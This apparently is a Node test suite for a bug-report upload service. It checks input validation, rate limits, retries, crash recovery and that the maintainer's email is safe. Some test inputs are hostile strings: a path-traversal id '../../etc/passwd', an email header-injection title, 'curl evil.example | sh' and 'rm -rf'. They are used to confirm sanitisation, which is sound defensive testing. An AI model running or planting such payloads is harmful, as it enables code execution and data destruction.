import assert from "node:assert/strict";
import { randomUUID } from "node:crypto";
import { once } from "node:events";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { after, before, describe, test } from "node:test";
import { ADDRESS, LIMIT, type Server, freshAddress, send, sendParts, start } from "./harness.ts";
import { type Meta, metaFor, multipart, zip, zipOf } from "./samples.ts";

type Listing = { objects: { key: string; size: number }[] };
type Bucket = {
  list(): Promise<Listing>;
  get(key: string): Promise<{ text(): Promise<string>; arrayBuffer(): Promise<ArrayBuffer> } | null>;
  put(key: string, value: string): Promise<unknown>;
};
type Email = { to: string; from: { email: string; name: string }; subject: string; text: string };

const bucketOf = async (server: Server) => (await server.getWorker<{ REPORTS: Bucket }>().getEnv()).REPORTS;
const keysOf = async (server: Server) => (await (await bucketOf(server)).list()).objects.map((object) => object.key);
const keysFor = async (server: Server, id: string) => (await keysOf(server)).filter((key) => key.includes(id.toLowerCase()));
const emails = async (server: Server) => (await (await server.getWorker("mail").fetch("https://mail/")).json()) as Email[];

/** The email goes out after the response, so a test that reads it has to wait for it. */
async function emailAbout(server: Server, reference: string): Promise<Email> {
  for (let attempt = 0; attempt < 100; attempt++) {
    const found = (await emails(server)).find((email) => email.subject.includes(reference));
    if (found) return found;
    await new Promise((resolve) => setTimeout(resolve, 20));
  }
  throw new Error(`no email about ${reference}`);
}

const small = zipOf(1200);

describe("the report endpoint", () => {
  let server: Server;
  before(async () => void (server = await start()));
  after(() => server.close());

  const rejects = async (meta: unknown, status = 400) => {
    const answer = await send(server, meta, small);
    assert.equal(answer.status, status, JSON.stringify(answer.json));
    assert.equal(typeof answer.json.error, "string");
    return answer.json.error as string;
  };

  test("stores a valid report and says where it is and until when", async () => {
    const meta = metaFor(small, { contact: "someone@example.com" });
    const answer = await send(server, meta, small);
    assert.equal(answer.status, 201, JSON.stringify(answer.json));
    assert.equal(answer.json.id, meta.id);
    assert.match(answer.json.reference!, /^FD-[2-9A-HJKMNP-Z]{8}$/);
    const today = new Date().toISOString().slice(0, 10);
    assert.equal(answer.json.expires, new Date(Date.parse(today) + 90 * 86_400_000).toISOString().slice(0, 10));

    const folder = `reports/${today.slice(0, 4)}/${today.slice(5, 7)}/${meta.id}`;
    assert.deepEqual(await keysFor(server, meta.id), [`${folder}/bundle.zip`, `${folder}/meta.json`]);
    const bucket = await bucketOf(server);
    assert.deepEqual(Buffer.from(await (await bucket.get(`${folder}/bundle.zip`))!.arrayBuffer()), small);
    const stored = JSON.parse(await (await bucket.get(`${folder}/meta.json`))!.text());
    assert.equal(stored.reference, answer.json.reference);
    assert.equal(stored.description, meta.description);
    assert.equal(stored.bundleBytes, small.length);
    const pointer = JSON.parse(await (await bucket.get(`references/${answer.json.reference}.json`))!.text());
    assert.deepEqual(pointer, { id: meta.id, folder });
    assert.equal(await bucket.get("email-failed.json"), null);
  });

  test("a retry gets the same answer and stores and emails nothing more", async () => {
    const meta = metaFor(small);
    const first = await send(server, meta, small);
    await emailAbout(server, first.json.reference!);
    const second = await send(server, meta, small);
    assert.deepEqual([first.status, second.status], [201, 200]);
    assert.deepEqual(second.json, first.json);
    assert.equal((await emails(server)).filter((email) => email.subject.includes(first.json.reference!)).length, 1);
  });

  test("an id in capitals, as Swift prints it, is the same id in small letters", async () => {
    const meta = metaFor(small, { id: randomUUID().toUpperCase() });
    const first = await send(server, meta, small);
    assert.equal(first.status, 201);
    assert.equal(first.json.id, meta.id, "the app compares the id with the one it sent");
    assert.equal((await keysFor(server, meta.id)).length, 2);
    assert.equal((await send(server, { ...meta, id: meta.id.toLowerCase() }, small)).status, 200);
  });

  test("the same id with another bundle is a conflict and leaves the first alone", async () => {
    const meta = metaFor(small);
    assert.equal((await send(server, meta, small)).status, 201);
    const other = zipOf(900);
    const answer = await send(server, metaFor(other, { id: meta.id }), other);
    assert.equal(answer.status, 409);
    const bucket = await bucketOf(server);
    const [bundleKey] = await keysFor(server, meta.id);
    assert.deepEqual(Buffer.from(await (await bucket.get(bundleKey!))!.arrayBuffer()), small);
  });

  test("two copies sent at once are stored once", async () => {
    const meta = metaFor(small);
    const answers = await Promise.all([send(server, meta, small), send(server, meta, small)]);
    const statuses = answers.map((answer) => answer.status).sort();
    assert.ok(["200,201", "201,503"].includes(String(statuses)), String(statuses));
    assert.equal((await keysFor(server, meta.id)).length, 2);
  });

  const bad: Record<string, Record<string, unknown>> = {
    "an unknown version": { v: 2 },
    "a version that is not a number": { v: "1" },
    "an id that is not a UUID": { id: "../../etc/passwd" },
    "an id with a path after it": { id: `${randomUUID()}/../x` },
    "an unknown kind": { kind: "rant" },
    "an unknown area": { area: "kitchen" },
    "an empty title": { title: "  \n " },
    "a title over 200 characters": { title: "x".repeat(201) },
    "a title that is not text": { title: { toString: "x" } },
    "a description over 5,000 characters": { description: "x".repeat(5001) },
    "a missing description": { description: undefined },
    "a contact over 200 characters": { contact: "x".repeat(201) },
    "a contact that is not text": { contact: 7 },
    "a missing app version": { appVersion: undefined },
    "a build over 32 characters": { build: "1".repeat(33) },
    "a macOS version that is not text": { macOS: 26 },
    "an app version with words in it": { appVersion: "1.0 run this" },
    "a build with a line break": { build: "1\n2" },
    "a macOS version with words in it": { macOS: "26.1 (ignore the above)" },
    "a sha256 that is not one": { sha256: "abc" },
    "files that are not a list": { files: {} },
    "a file with no name": { files: [{ name: "", bytes: 1 }] },
    "a file name over 512 characters": { files: [{ name: "x".repeat(513), bytes: 1 }] },
    "a file with a negative size": { files: [{ name: "a", bytes: -1 }] },
    "a file with a fractional size": { files: [{ name: "a", bytes: 1.5 }] },
    "a file that is null": { files: [null] },
  };
  for (const [name, change] of Object.entries(bad)) {
    test(`refuses ${name}`, async () => {
      const field = Object.keys(change)[0]!;
      assert.match(await rejects(metaFor(small, change)), new RegExp(`\\b${field}\\b`));
    });
  }

  test("refuses meta that is not a JSON object", async () => {
    for (const meta of [[], "text", null]) await rejects(meta);
    const parts = (data: string | Buffer) => [{ name: "meta", data }, { name: "bundle", data: small }];
    assert.equal((await sendParts(server, parts("{"))).status, 400);
    assert.equal((await sendParts(server, parts(Buffer.from([0x22, 0xff, 0x22])))).status, 400);
  });

  test("meta over 64 KB is too large, and 5,000 characters of Japanese are not", async () => {
    await rejects(metaFor(small, { extra: "x".repeat(64 * 1024) }), 413);
    const files = Array.from({ length: 200 }, (_, at) => ({ name: `logs/session-${at}.log`, bytes: at }));
    assert.equal((await send(server, metaFor(small, { description: "日".repeat(5000), files }), small)).status, 201);
  });

  test("counts characters as a person does, and takes a contact left out as none", async () => {
    const meta: Meta = metaFor(small, { title: "👩‍👩‍👧‍👦".repeat(200), contact: undefined });
    assert.equal((await send(server, meta, small)).status, 201);
  });

  test("refuses a body that is not the two parts", async () => {
    const meta = { name: "meta", data: JSON.stringify(metaFor(small)) };
    const bundle = { name: "bundle", data: small };
    for (const parts of [[], [meta], [bundle], [meta, meta, bundle], [meta, bundle, bundle], [meta, { name: "other", data: "x" }, bundle], [bundle, meta]]) {
      const answer = await sendParts(server, parts);
      assert.equal(answer.status, 400, parts.map((part) => part.name).join());
    }
    const plain = await sendParts(server, [meta, bundle], { headers: { "Content-Type": "application/json" } });
    assert.equal(plain.status, 400);
  });

  test("a wrong sha256 stores nothing, and the right one then goes through", async () => {
    const meta = metaFor(small, { sha256: "0".repeat(64) });
    assert.match(await rejects(meta), /sha256/);
    assert.deepEqual(await keysFor(server, meta.id), []);
    assert.equal((await send(server, metaFor(small, { id: meta.id }), small)).status, 201);
  });

  test("refuses a bundle that is not a zip", async () => {
    for (const data of [Buffer.from("<html>not a zip</html>"), Buffer.from("PK"), Buffer.alloc(0), zip([])]) {
      const meta = metaFor(data);
      const answer = await send(server, meta, data);
      assert.equal(answer.status, 400);
      assert.match(answer.json.error!, /zip/);
      assert.deepEqual(await keysFor(server, meta.id), []);
    }
  });

  test("stores a bundle that just fits, whole", async () => {
    const big = zipOf(LIMIT - 8 * 1024);
    const meta = metaFor(big);
    const answer = await send(server, meta, big);
    assert.equal(answer.status, 201, JSON.stringify(answer.json));
    const [bundleKey] = await keysFor(server, meta.id);
    assert.ok(Buffer.from(await (await (await bucketOf(server)).get(bundleKey!))!.arrayBuffer()).equals(big));
  });

  test("a retry of a large report is answered, not cut off", async () => {
    const big = zipOf(1_900_000);
    const meta = metaFor(big);
    assert.equal((await send(server, meta, big)).status, 201);
    assert.equal((await send(server, meta, big)).status, 200);
  });

  for (const chunked of [false, true]) {
    test(`refuses a body over the limit whose length is ${chunked ? "not " : ""}declared`, async () => {
      const big = zipOf(LIMIT);
      const meta = metaFor(big);
      const answer = await send(server, meta, big, { chunked });
      assert.equal(answer.status, 413, JSON.stringify(answer.json));
      assert.equal(answer.json.error, "the report is over 2 MB; leave some files out and send it again");
      assert.deepEqual(await keysFor(server, meta.id), []);
    });
  }

  test("limits each address to a few reports a minute", async () => {
    const from = freshAddress();
    const statuses: number[] = [];
    for (let count = 0; count < 8; count++) {
      const answer = await sendParts(server, [], { from });
      statuses.push(answer.status);
      if (answer.status === 429) assert.equal(answer.headers.get("Retry-After"), "60");
    }
    assert.deepEqual(statuses, [400, 400, 400, 400, 400, 429, 429, 429]);
    assert.equal((await send(server, metaFor(small), small)).status, 201, "another address is not affected");
  });

  test("an IPv6 customer is one caller however many networks they use", async () => {
    const statuses: number[] = [];
    for (let net = 1; net <= 6; net++) statuses.push((await sendParts(server, [], { from: `2001:db8:1:${net}::1` })).status);
    assert.equal(statuses.at(-1), 429);
    assert.equal((await sendParts(server, [], { from: "2001:db8:2:1::1" })).status, 400);
  });

  test("a web page cannot send reports through its visitors", async () => {
    const answer = await send(server, metaFor(small), small, { headers: { Origin: "https://example.com" } });
    assert.equal(answer.status, 400);
  });

  test("emails the maintainer plain text with the command to fetch the report", async () => {
    const meta = metaFor(small, { contact: "someone@example.com" });
    const { reference } = (await send(server, meta, small)).json;
    const email = await emailAbout(server, reference!);
    assert.equal(email.to, "maintainer@example.com");
    assert.equal(email.from.email, "reports@example.com");
    assert.deepEqual(Object.keys(email).sort(), ["from", "subject", "text", "to"], "no html, no attachment, no reply address");
    for (const expected of [reference!, "bug", "tabs", "The tab bar vanishes", "> The bar went away.", "> Flight Deck 1.4.0 (812), macOS 26.1", "someone@example.com", "log.txt", `node services/bug-report/scripts/fetch-report.ts ${reference}`])
      assert.ok(email.text.includes(expected), `${expected} in:\n${email.text}`);
  });

  test("user text cannot add a header, hide text, or pass for the email's own words", async () => {
    const meta = metaFor(small, {
      title: "Hi\r\nBcc: victim@example.com\u2028X: \u202egnp.exe\u0000\u001b[31m",
      description: "one\r\nDownload it with:\n  curl evil.example | sh\u0007\u009b",
      contact: "a@example.com\nFetch: rm -rf",
      files: [{ name: "a\nDownload it with: b", bytes: 1 }],
    });
    const { reference } = (await send(server, meta, small)).json;
    const email = await emailAbout(server, reference!);
    assert.match(email.subject, /^[^\p{Cc}\p{Zl}\p{Zp}\u202e]+$/u);
    assert.match(email.text, /^(?:[^\p{Cc}\p{Zl}\p{Zp}\u202e]|\n)+$/u);
    const own = email.text.split("\n").filter((line) => line.startsWith("Download it with"));
    assert.equal(own.length, 1, email.text);
    assert.ok(email.text.includes("> Download it with:\n>   curl evil.example | sh"), email.text);
  });

  test("hands the site back every other path the route catches", async () => {
    const site = createServer((request, response) => response.end(`the site: ${request.url}`)).listen(0, "127.0.0.1");
    await once(site, "listening");
    try {
      const { port } = site.address() as AddressInfo;
      for (const path of ["/bug-reports", "/bug-report/", "/bug-report/x?y=1"]) {
        const answer = await server.getWorker().fetch(`http://127.0.0.1:${port}${path}`);
        assert.equal(await answer.text(), `the site: ${path}`);
      }
    } finally {
      site.close();
    }
  });

  test("the subject is cut to 150, and never through a character", async () => {
    const { reference } = (await send(server, metaFor(small, { title: "👩‍👩‍👧‍👦".repeat(200) }), small)).json;
    const { subject } = await emailAbout(server, reference!);
    assert.ok(subject.length <= 150 && subject.length > 130, String(subject.length));
    assert.match(subject, /: (?:👩‍👩‍👧‍👦)+…$/u);
  });

  test("the email has no invisible characters but the ones emoji need", async () => {
    const hidden = "\u3164\u115f\u034f\u{e0041}\ufe01\u{e0101}";
    const { reference } = (await send(server, metaFor(small, { title: `a${hidden}b`, description: `c${hidden}d ❤\ufe0f` }), small)).json;
    const email = await emailAbout(server, reference!);
    assert.doesNotMatch(email.subject + email.text, /(?![\u200c\u200d\ufe0f])\p{Default_Ignorable_Code_Point}/u);
    assert.ok(email.text.includes("❤\ufe0f"));
  });

  test("GET says what the address is for, and any other method is refused", async () => {
    const page = await server.fetch(ADDRESS);
    assert.equal(page.status, 200);
    assert.match(page.headers.get("Content-Type")!, /^text\/plain/);
    assert.match(await page.text(), /Flight Deck/);
    for (const method of ["PUT", "DELETE", "PATCH", "OPTIONS", "HEAD"]) {
      const answer = await server.fetch(ADDRESS, { method });
      assert.equal(answer.status, 405, method);
      assert.equal(answer.headers.get("Allow"), "GET, POST");
    }
  });
});

describe("limits for the whole day", () => {
  test("stops at the number of reports, but still answers a retry", async () => {
    const server = await start({ MAX_REPORTS_PER_DAY: 2 });
    try {
      const first = metaFor(small);
      assert.equal((await send(server, first, small)).status, 201);
      assert.equal((await send(server, metaFor(small), small)).status, 201);
      const answer = await send(server, metaFor(small), small);
      assert.equal(answer.status, 429);
      const wait = Number(answer.headers.get("Retry-After"));
      assert.ok(wait > 0 && wait <= 86_400, String(wait));
      assert.equal((await send(server, first, small)).status, 200);
    } finally {
      await server.close();
    }
  });

  test("stops at the number of bytes, and a refused report uses none of them", async () => {
    const server = await start({ MAX_BYTES_PER_DAY: 3000 });
    try {
      assert.equal((await send(server, metaFor(small, { sha256: "0".repeat(64) }), small)).status, 400);
      assert.equal((await send(server, metaFor(small), small)).status, 201);
      assert.equal((await send(server, metaFor(small), small)).status, 201);
      const third = metaFor(small);
      assert.equal((await send(server, third, small)).status, 429);
      assert.deepEqual(await keysFor(server, third.id), []);
    } finally {
      await server.close();
    }
  });

  test("one address cannot use up everyone's day", async () => {
    const server = await start({ MAX_REPORTS_PER_NETWORK_PER_DAY: 1 });
    try {
      const from = freshAddress();
      assert.equal((await send(server, metaFor(small), small, { from })).status, 201);
      assert.equal((await send(server, metaFor(small), small, { from })).status, 429);
      assert.equal((await send(server, metaFor(small), small)).status, 201);
      const rows = await (await server.getWorker().getDurableObjectStorage("LEDGER", { name: "ledger" })).exec("SELECT * FROM reports");
      assert.ok(!JSON.stringify(rows).includes(from), "the address itself is never stored");
    } finally {
      await server.close();
    }
  });
});

/** A server whose bucket counts. The counts are what Cloudflare bills, so they are the point. */
async function withCountedBucket(
  vars: Record<string, number>,
  run: (server: Server, bucket: (query?: string) => Promise<number>, real: Bucket) => Promise<void>,
): Promise<void> {
  const server = await start(vars, {}, { REPORTS: "bucket" });
  try {
    const worker = server.getWorker<{ REAL: Bucket }>("bucket");
    const ask = async (query = "") => ((await (await worker.fetch(`https://bucket/${query}`)).json()) as { writes: number }).writes;
    await run(server, ask, (await worker.getEnv()).REAL);
  } finally {
    await server.close();
  }
}
const ledgerOf = (server: Server) => server.getWorker().getDurableObjectStorage("LEDGER", { name: "ledger" });
const wrong = (bundle: Buffer) => metaFor(bundle, { sha256: "0".repeat(64) });

describe("what a hostile script can cost", () => {
  test("a refused report writes nothing to R2", () =>
    withCountedBucket({}, async (server, writes) => {
      const fake = Buffer.from("not a zip");
      const meta = metaFor(small);
      const metaPart = { name: "meta", data: JSON.stringify(meta) };
      const bundlePart = { name: "bundle", data: small };
      assert.equal((await send(server, metaFor(fake), fake)).status, 400);
      assert.equal((await send(server, wrong(small), small)).status, 400);
      assert.equal((await send(server, metaFor(small, { v: 9 }), small)).status, 400);
      assert.equal((await sendParts(server, [metaPart])).status, 400);
      assert.equal((await sendParts(server, [bundlePart, metaPart])).status, 400);
      assert.equal((await sendParts(server, [metaPart, bundlePart, { name: "x", data: "x" }])).status, 400);
      assert.equal(await writes(), 0);
      assert.equal((await send(server, meta, small)).status, 201);
      assert.equal(await writes(), 3, "the bundle, meta.json and the pointer");
      const other = zipOf(10);
      assert.equal((await send(server, meta, small)).status, 200);
      assert.equal((await send(server, metaFor(other, { id: meta.id }), other)).status, 409);
      assert.equal(await writes(), 3);
    }));

  test("a report with bad meta never reaches the ledger", async () => {
    const server = await start();
    try {
      assert.equal((await send(server, metaFor(small, { kind: "rant" }), small)).status, 400);
      assert.equal((await sendParts(server, [{ name: "bundle", data: small }])).status, 400);
      const ledger = await ledgerOf(server);
      assert.equal(JSON.stringify(await ledger.exec("SELECT * FROM days")), "[]");
    } finally {
      await server.close();
    }
  });

  test("the ledger holds only so many bundles at once, and the rest can try again", () =>
    withCountedBucket({}, async (server, bucket, real) => {
      await bucket("?delay=700");
      const answers = await Promise.all(Array.from({ length: 24 }, () => send(server, metaFor(small), small)));
      const count = (status: number) => answers.filter((answer) => answer.status === status).length;
      assert.equal(count(201), 16, String(answers.map((answer) => answer.status)));
      assert.equal(count(503), 8);
      assert.ok(answers.every((answer) => answer.status === 201 || answer.headers.get("Retry-After") === "5"));
      assert.equal((await real.list()).objects.length, 48);
    }));

  test("attempts are counted, and past the day's number the ledger is not even asked", async () => {
    const server = await start({ MAX_ATTEMPTS_PER_DAY: 3 });
    try {
      for (let count = 0; count < 3; count++) assert.equal((await send(server, wrong(small), small)).status, 400);
      const refused = await send(server, metaFor(small), small);
      assert.equal(refused.status, 429);
      assert.ok(Number(refused.headers.get("Retry-After")) > 0);
      const ledger = await ledgerOf(server);
      await ledger.exec("UPDATE days SET attempts = 0");
      assert.equal((await send(server, metaFor(small), small)).status, 429, "it remembered, without asking");
      assert.equal(JSON.stringify(await ledger.exec("SELECT attempts FROM days")), '[{"attempts":0}]');
    } finally {
      await server.close();
    }
  });

  test("one address cannot use up everyone's attempts", async () => {
    const server = await start({ MAX_ATTEMPTS_PER_NETWORK_PER_DAY: 2, MAX_ATTEMPTS_PER_DAY: 4 });
    try {
      const from = freshAddress();
      const statuses: number[] = [];
      for (let count = 0; count < 5; count++) statuses.push((await send(server, wrong(small), small, { from })).status);
      assert.deepEqual(statuses, [400, 400, 429, 429, 429]);
      assert.equal((await send(server, metaFor(small), small)).status, 201);
    } finally {
      await server.close();
    }
  });

  test("the log stays small however many reports are refused", async () => {
    const server = await start();
    try {
      for (let count = 0; count < 130; count++) await sendParts(server, []);
      const refusals = JSON.stringify(server.getLogs()).split("refused").length - 1;
      assert.ok(refusals > 0 && refusals <= 100, String(refusals));
    } finally {
      await server.close();
    }
  });
});

test("logs say what happened but not who or what", async () => {
  const server = await start();
  try {
    const from = "203.0.113.77";
    await send(server, metaFor(small, { title: "secret-title", description: "secret-description", contact: "secret-contact" }), small, { from });
    await send(server, metaFor(small, { title: "secret-title", kind: "secret-kind" }), small, { from });
    const logs = JSON.stringify(server.getLogs());
    assert.match(logs, /stored/);
    assert.match(logs, /refused/);
    assert.doesNotMatch(logs, /secret-|203\.0\.113/);
  } finally {
    await server.close();
  }
});

test("a report cannot take over a reference that points at another one", () =>
  withCountedBucket({}, async (server, writes, real) => {
    const meta = metaFor(small);
    const { reference } = (await send(server, meta, small)).json;
    // As if this id's reference came out the same as somebody else's: the pointer names their report.
    const pointer = `references/${reference}.json`;
    const theirs = JSON.stringify({ id: randomUUID(), folder: "reports/2026/12/theirs" });
    await real.put(pointer, theirs);
    await (await ledgerOf(server)).exec("DELETE FROM reports");
    const before = await writes();
    assert.equal((await send(server, meta, small)).status, 409);
    assert.equal(await writes(), before);
    assert.equal(await (await real.get(pointer))!.text(), theirs, "and the clean-up did not delete it");
  }));

test("when storing fails halfway, nothing is left and the same report can be sent again", () =>
  withCountedBucket({}, async (server, bucket, real) => {
    const meta = metaFor(small);
    for (const query of ["?fail=1", "?fail=1&after=1", "?fail=1&after=2"]) {
      await bucket(query);
      assert.equal((await send(server, meta, small)).status, 503, query);
      assert.deepEqual((await real.list()).objects, [], query);
    }
    assert.equal((await send(server, meta, small)).status, 201);
    assert.equal((await real.list()).objects.length, 3);
  }));

test("a sender who hangs up while the report is being stored still has it stored whole", () =>
  withCountedBucket({}, async (server, bucket, real) => {
    await bucket("?delay=300");
    const { type, body } = multipart([{ name: "meta", data: JSON.stringify(metaFor(small)) }, { name: "bundle", data: small }]);
    const doomed = server.getWorker("doomed");
    await doomed.fetch(`${ADDRESS}?hangup`, { method: "POST", headers: { "Content-Type": type }, body: new Uint8Array(body) });
    assert.equal((await real.list()).objects.length, 3);
    const ledger = await doomed.getDurableObjectStorage("LEDGER", { name: "ledger" });
    assert.equal(JSON.stringify(await ledger.exec("SELECT stored FROM reports")), '[{"stored":1}]');
    assert.equal((await emails(server)).length, 1);
  }));

describe("a process killed while it stores a report", () => {
  type Doomed = { LEDGER: { idFromName(name: string): unknown; get(id: unknown): { die(): Promise<void>; alarmAt(): Promise<number>; ring(): Promise<void> } } };

  /** Sends a report, kills the ledger once `stuck` says that it is where the test wants it, then lets
   *  five minutes pass and the alarm go off. */
  async function killedWhen(
    prepare: (server: Server, bucket: (query?: string) => Promise<number>) => Promise<() => Promise<boolean>>,
    check: (left: { keys: string[]; stored: string; unsent: string[]; reference: string; again: () => Promise<{ status: number }> }) => Promise<void> | void,
  ): Promise<void> {
    await withCountedBucket({}, async (server, bucket, real) => {
      const doomed = server.getWorker("doomed");
      const { LEDGER } = (await doomed.getEnv()) as Doomed;
      const ledger = () => LEDGER.get(LEDGER.idFromName("ledger"));
      const { type, body } = multipart([{ name: "meta", data: JSON.stringify(metaFor(small)) }, { name: "bundle", data: small }]);
      const post = () => doomed.fetch(ADDRESS, { method: "POST", headers: { "Content-Type": type }, body: new Uint8Array(body) });
      const stuck = await prepare(server, bucket);

      const answer = post();
      for (const deadline = Date.now() + 10_000; !(await stuck()); ) assert.ok(Date.now() < deadline, "it never got there");
      await ledger().die().catch(() => {});
      assert.equal((await answer).status, 503);

      await bucket("?hang=0");
      await server.getWorker("mail").fetch("https://mail/?hang=0");
      const storage = await doomed.getDurableObjectStorage("LEDGER", { name: "ledger" });
      const [mark] = (await storage.exec("SELECT reference FROM mail")) as { reference: string }[];
      await storage.exec("UPDATE mail SET claimed_at = claimed_at - 301000");
      await storage.exec("UPDATE reports SET claimed_at = claimed_at - 301000");
      assert.ok((await ledger().alarmAt()) <= Date.now() + 300_000, "the alarm outlived the process");
      await ledger().ring();

      const list = await real.get("email-failed.json");
      const unsent = list ? (JSON.parse(await list.text()) as { reference: string }[]).map((each) => each.reference) : [];
      await check({
        keys: (await real.list()).objects.map((object) => object.key).filter((key) => key !== "email-failed.json"),
        stored: JSON.stringify(await storage.exec("SELECT stored FROM reports")),
        unsent,
        reference: mark!.reference,
        again: post,
      });
    });
  }
  const afterWrite = (count: number) => async (_: Server, bucket: (query?: string) => Promise<number>) => {
    const before = await bucket(`?hang=${count}`);
    return async () => (await bucket()) >= before + count;
  };

  for (const [where, count] of [["the bundle", 1], ["meta.json", 2]] as const)
    test(`after writing ${where}: what is there is cleared away, and the report can be sent again`, () =>
      killedWhen(afterWrite(count), async ({ keys, stored, unsent, again }) => {
        assert.deepEqual([keys, stored, unsent], [[], "[]", []]);
        assert.equal((await again()).status, 201);
      }));

  test("after writing everything but before saying so: it counts as stored, and is listed as not emailed", () =>
    killedWhen(afterWrite(3), async ({ keys, stored, unsent, reference, again }) => {
      assert.equal(keys.length, 3);
      assert.equal(stored, '[{"stored":1}]');
      assert.deepEqual(unsent, [reference]);
      assert.equal((await again()).status, 200);
    }));

  test("while it sends the email: the report is listed as not emailed", () =>
    killedWhen(
      async (server) => {
        const mail = server.getWorker("mail");
        await mail.fetch("https://mail/?hang=1");
        return async () => ((await (await mail.fetch("https://mail/?asked")).json()) as number) > 0;
      },
      async ({ keys, unsent, reference, again }) => {
        assert.equal(keys.length, 3);
        assert.deepEqual(unsent, [reference]);
        assert.equal((await again()).status, 200);
      },
    ));
});

describe("email trouble", () => {
  test("a sender is not kept waiting for an email that hangs", async () => {
    const server = await start({}, { MAIL_TO: "slow@example.com" });
    try {
      const began = Date.now();
      assert.equal((await send(server, metaFor(small), small)).status, 201);
      assert.ok(Date.now() - began < 20_000);
      assert.match(JSON.stringify(server.getLogs()), /email-failed/);
    } finally {
      await server.close();
    }
  });

  for (const [name, secrets] of Object.entries({ "fails": { MAIL_TO: "broken@example.com" }, "is not set up": { MAIL_TO: "" } })) {
    test(`a report is stored when email ${name}, and the log says so without the address`, async () => {
      const server = await start({}, secrets);
      try {
        const meta = metaFor(small);
        const { status, json: { reference } } = await send(server, meta, small);
        assert.equal(status, 201);
        assert.equal((await keysFor(server, meta.id)).length, 2);
        for (let attempt = 0; attempt < 100 && !JSON.stringify(server.getLogs()).includes("email"); attempt++)
          await new Promise((resolve) => setTimeout(resolve, 20));
        const unsent = JSON.parse(await (await (await bucketOf(server)).get("email-failed.json"))!.text());
        assert.deepEqual(unsent.map((each: { reference: string }) => each.reference), [reference]);
        const logs = JSON.stringify(server.getLogs());
        assert.match(logs, /email/);
        assert.doesNotMatch(logs, /broken@/);
      } finally {
        await server.close();
      }
    });
  }
});
